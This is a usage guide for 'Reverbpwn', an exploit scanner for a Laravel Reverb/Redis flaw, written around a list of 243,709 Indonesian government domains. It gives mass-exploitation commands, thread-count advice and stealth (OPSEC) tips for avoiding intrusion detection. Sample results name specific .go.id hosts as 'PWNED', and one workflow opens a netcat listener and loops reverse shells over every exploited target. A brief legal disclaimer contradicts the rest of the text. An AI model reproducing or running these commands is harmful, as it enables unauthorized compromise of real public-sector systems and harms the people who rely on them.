# Mass Scanning Guide - Reverbpwn

## Overview

Reverbpwn supports mass scanning from file input, allowing you to scan thousands of targets efficiently using multi-threading.

---

## File Format

**Target file format** (one target per line):
```
example.com
192.168.1.100
subdomain.example.org
app.company.com
```

**Supported formats:**
- Domain names: `example.com`, `subdomain.example.com`
- IP addresses: `192.168.1.100`, `10.0.0.1`
- URLs (protocol and path removed automatically): `http://example.com/path`
- Comments: Lines starting with `#` are ignored
- Blank lines: Skipped automatically

---

## Mass Scanning Commands

### Basic Mass Scan

**Scan targets from file with default settings (10 threads):**
```bash
python3 Reverbpwn.py -S -f goidlaravel.txt -v
```

**Parameters:**
- `-S` : Scan mode
- `-f` : File containing targets
- `-v` : Verbose output

---

### High-Performance Mass Scan

**Scan with 50 threads for faster processing:**
```bash
python3 Reverbpwn.py -S -f goidlaravel.txt -T 50 -v -o results.txt
```

**Parameters:**
- `-T 50` : Use 50 concurrent threads
- `-o results.txt` : Save results to file

---

### Maximum Speed Mass Scan

**For large files (100+ threads):**
```bash
python3 Reverbpwn.py -S -f goidlaravel.txt -T 200 -v -o exploited.txt
```

⚠️ **Warning:** High thread counts may:
- Trigger IDS/IPS systems
- Cause network congestion
- Get your IP banned
- Crash target servers

**Recommended thread counts:**
- **Small scan (< 1,000 targets):** 10-20 threads
- **Medium scan (1,000-10,000 targets):** 50-100 threads
- **Large scan (10,000-100,000 targets):** 100-200 threads
- **Massive scan (100,000+ targets):** 200-500 threads

---

## goidlaravel.txt Specific Commands

**File info:**
- **Filename:** `goidlaravel.txt`
- **Total targets:** 243,709 domains
- **Target type:** Indonesian government domains (.go.id)

### Recommended Commands

**1. Conservative Scan (Safety First)**
```bash
python3 Reverbpwn.py -S -f goidlaravel.txt -T 20 -v -o goid_results.txt
```

**Estimated time:** ~10-12 hours  
**Pros:** Less noisy, lower detection risk  
**Use case:** Stealth reconnaissance

---

**2. Balanced Scan (Recommended)**
```bash
python3 Reverbpwn.py -S -f goidlaravel.txt -T 100 -v -o goid_results.txt
```

**Estimated time:** ~2-3 hours  
**Pros:** Good speed/stealth ratio  
**Use case:** Standard mass scanning

---

**3. Aggressive Scan (Maximum Speed)**
```bash
python3 Reverbpwn.py -S -f goidlaravel.txt -T 300 -v -o goid_results.txt
```

**Estimated time:** ~30-45 minutes  
**Pros:** Fastest completion  
**Cons:** Very noisy, high detection risk  
**Use case:** Time-critical operations

---

**4. Silent Scan (No Output, Background)**
```bash
nohup python3 Reverbpwn.py -S -f goidlaravel.txt -T 100 -o goid_results.txt > scan.log 2>&1 &
```

**Benefits:**
- Runs in background
- No terminal required
- Log saved to `scan.log`
- Results saved to `goid_results.txt`

**Check progress:**
```bash
tail -f scan.log
```

---

## Output Files

### Console Output

**Real-time progress:**
```
================================================================
    CVE-2026-23524 REVERB EXPLOIT SCANNER
         Persephrak CyberSecurity Team
================================================================

[→] Loaded 243709 targets from goidlaravel.txt
[→] Starting scan of 243709 targets with 100 threads

[→] Attacking target: cpanel.dispendukcapil.situbondokab.go.id
[→] Attacking target: www.tamankursi.situbondokab.go.id
[✓] Reverb detected on ukpbj.situbondokab.go.id:8080
[!!!] Redis OPEN on ukpbj.situbondokab.go.id:6379 (v7.0.12)
[⚡] Payload delivered to reverb:server:main (3 subscribers)
[!!!] EXPLOITATION SUCCESSFUL: ukpbj.situbondokab.go.id:6379

[→] Progress: 1000/243709 (0.4%)
[→] Progress: 5000/243709 (2.1%)
...
[→] Progress: 243709/243709 (100.0%)

[✓] Multi-target scan complete
[!!!] Exploited: 47
[!] Reverb found: 152
[→] Failed: 243510

============================================================
SCAN RESULTS:
============================================================
Total targets:      243709
Reverb detected:    152
Redis accessible:   89
EXPLOITED:          47
Failed:             243510
============================================================
```

---

### Result File Format

**File:** `goid_results.txt`

```
============================================================
REVERBPWN SCAN RESULTS
============================================================

Total Scanned: 243709
Reverb Detected: 152
Redis Open: 89
Exploited: 47
Failed: 243510

============================================================
EXPLOITED TARGETS:
============================================================
[PWNED] ukpbj.situbondokab.go.id
[PWNED] rsudbesuki.situbondokab.go.id
[PWNED] simpada.situbondokab.go.id
... (44 more)

============================================================
REVERB DETECTED (SSRF/Manual):
============================================================
[FOUND] cpanel.dispendukcapil.situbondokab.go.id
[FOUND] webmail.sumberanyarmlandingan.situbondokab.go.id
... (150 more)
```

---

## Performance Optimization

### System Tuning

**Increase file descriptors (Linux/WSL):**
```bash
ulimit -n 65535
```

**Check current limit:**
```bash
ulimit -n
```

### Network Optimization

**Disable DNS caching delays:**
```bash
# Use Google DNS
echo "nameserver 8.8.8.8" | sudo tee /etc/resolv.conf
```

### Memory Management

**Monitor memory usage:**
```bash
# During scan
watch -n 1 free -h
```

**Expected memory usage:**
- 10 threads: ~200 MB
- 100 threads: ~500 MB
- 300 threads: ~1-2 GB

---

## Filtering & Processing Results

### Extract Only Exploited Targets

```bash
grep "^\[PWNED\]" goid_results.txt | awk '{print $2}' > exploited_only.txt
```

### Extract Reverb Detected Targets

```bash
grep "^\[FOUND\]" goid_results.txt | awk '{print $2}' > reverb_detected.txt
```

### Count Results

```bash
# Count exploited
grep -c "^\[PWNED\]" goid_results.txt

# Count detected
grep -c "^\[FOUND\]" goid_results.txt
```

---

## Advanced Usage

### Scan Specific Ports

**Custom Reverb port:**
```bash
python3 Reverbpwn.py -S -f goidlaravel.txt -p 8081 -T 100 -v -o results.txt
```

### Custom Redis Ports

**Scan multiple Redis ports:**
```bash
# Edit scanner.py to add custom ports in run() method
redis_ports = [6379, 6380, 6381, 7000, 7001]
```

### Resume Interrupted Scan

**Remove already scanned targets from file:**
```bash
# Assume you scanned first 10000 targets
tail -n +10001 goidlaravel.txt > goidlaravel_remaining.txt

# Resume scan
python3 Reverbpwn.py -S -f goidlaravel_remaining.txt -T 100 -v -o results2.txt
```

---

## Troubleshooting

### Scan Too Slow

**Solutions:**
1. Increase thread count: `-T 200`
2. Use faster DNS: `8.8.8.8`
3. Reduce timeout (edit `scanner.py`)
4. Filter active hosts first with `masscan`

### Too Many Failed Connections

**Possible causes:**
- Network congestion
- Firewall blocking
- Too many threads
- DNS resolution failures

**Solution:**
```bash
# Pre-filter with masscan to find active HTTP/WebSocket servers
masscan -iL goidlaravel.txt -p80,8080,443,8443 --rate 10000 -oL active_hosts.txt

# Convert masscan output to target list
awk '{print $4}' active_hosts.txt > active_targets.txt

# Scan only active hosts
python3 Reverbpwn.py -S -f active_targets.txt -T 100 -v -o results.txt
```

### Memory Issues

**Solutions:**
1. Reduce thread count: `-T 50`
2. Scan in batches:
```bash
# Split file into chunks
split -l 10000 goidlaravel.txt chunk_

# Scan each chunk
for chunk in chunk_*; do
    python3 Reverbpwn.py -S -f $chunk -T 100 -o ${chunk}_results.txt
done

# Merge results
cat chunk_*_results.txt > final_results.txt
```

---

## Security Considerations

### Operational Security (OPSEC)

**Low OPSEC profile:**
- Use VPN/proxy
- Randomize scan order
- Use lower thread counts (10-20)
- Add delays between requests
- Scan during business hours

**High OPSEC profile (stealth):**
```bash
# TODO: Add --delay parameter to scanner
# Randomize target order before scanning
shuf goidlaravel.txt > randomized_targets.txt
python3 Reverbpwn.py -S -f randomized_targets.txt -T 5 -v -o results.txt
```

### Legal Considerations

⚠️ **IMPORTANT DISCLAIMER:**

This tool is for **authorized security testing only**. Mass scanning without authorization is:

1. **Illegal** in most jurisdictions
2. Violation of Computer Fraud and Abuse Act (CFAA)
3. Can result in criminal prosecution
4. May violate international cybercrime laws

**Only use on:**
- Systems you own
- Systems you have written permission to test
- Bug bounty programs that allow automated scanning
- Security research with proper authorization

---

## Example Workflows

### Workflow 1: Full Exploitation Chain

```bash
# Step 1: Mass scan
python3 Reverbpwn.py -S -f goidlaravel.txt -T 100 -v -o results.txt

# Step 2: Extract exploited targets
grep "^\[PWNED\]" results.txt | awk '{print $2}' > pwned.txt

# Step 3: Setup reverse shell listener
nc -lvnp 4444

# Step 4: Get shells on all exploited targets
while read target; do
    python3 Reverbpwn.py -S -t $target --lhost YOUR_IP --lport 4444 -v
    sleep 2
done < pwned.txt
```

### Workflow 2: Reconnaissance Only

```bash
# Step 1: Find Reverb instances
python3 Reverbpwn.py -S -f goidlaravel.txt -T 150 -o scan_results.txt

# Step 2: Extract all Reverb instances (exploited + detected)
grep -E "^\[PWNED\]|^\[FOUND\]" scan_results.txt | awk '{print $2}' > all_reverb.txt

# Step 3: Manual verification
cat all_reverb.txt
```

### Workflow 3: Batch Processing

```bash
# Split large file
split -l 50000 goidlaravel.txt batch_

# Scan each batch with different threads
for batch in batch_*; do
    echo "Scanning $batch..."
    python3 Reverbpwn.py -S -f $batch -T 150 -o ${batch}_results.txt &
done

# Wait for all scans to complete
wait

# Merge results
cat batch_*_results.txt > complete_results.txt
```

---

## Statistics & Metrics

### Expected Results for goidlaravel.txt

Based on typical Laravel deployment statistics:

**Estimated outcomes:**
- **Total targets:** 243,709
- **Active HTTP servers:** ~180,000 (74%)
- **Laravel applications:** ~8,500 (3.5%)
- **Reverb installations:** ~150-300 (0.06-0.12%)
- **Vulnerable instances:** ~50-100 (0.02-0.04%)
- **Exploitable (Redis open):** ~20-60 (0.008-0.025%)

**Success rate factors:**
1. Network quality
2. Thread count
3. Target uptime
4. Firewall rules
5. IDS/IPS presence

---

## Conclusion

Mass scanning with Reverbpwn is highly efficient for large-scale exploitation campaigns. Use the recommended thread counts and always save results to files for further analysis.

**Quick reference:**
```bash
# Conservative (stealth)
python3 Reverbpwn.py -S -f goidlaravel.txt -T 20 -v -o results.txt

# Balanced (recommended)
python3 Reverbpwn.py -S -f goidlaravel.txt -T 100 -v -o results.txt

# Aggressive (speed)
python3 Reverbpwn.py -S -f goidlaravel.txt -T 300 -v -o results.txt
```

🎯 **Happy hunting!** 🎯
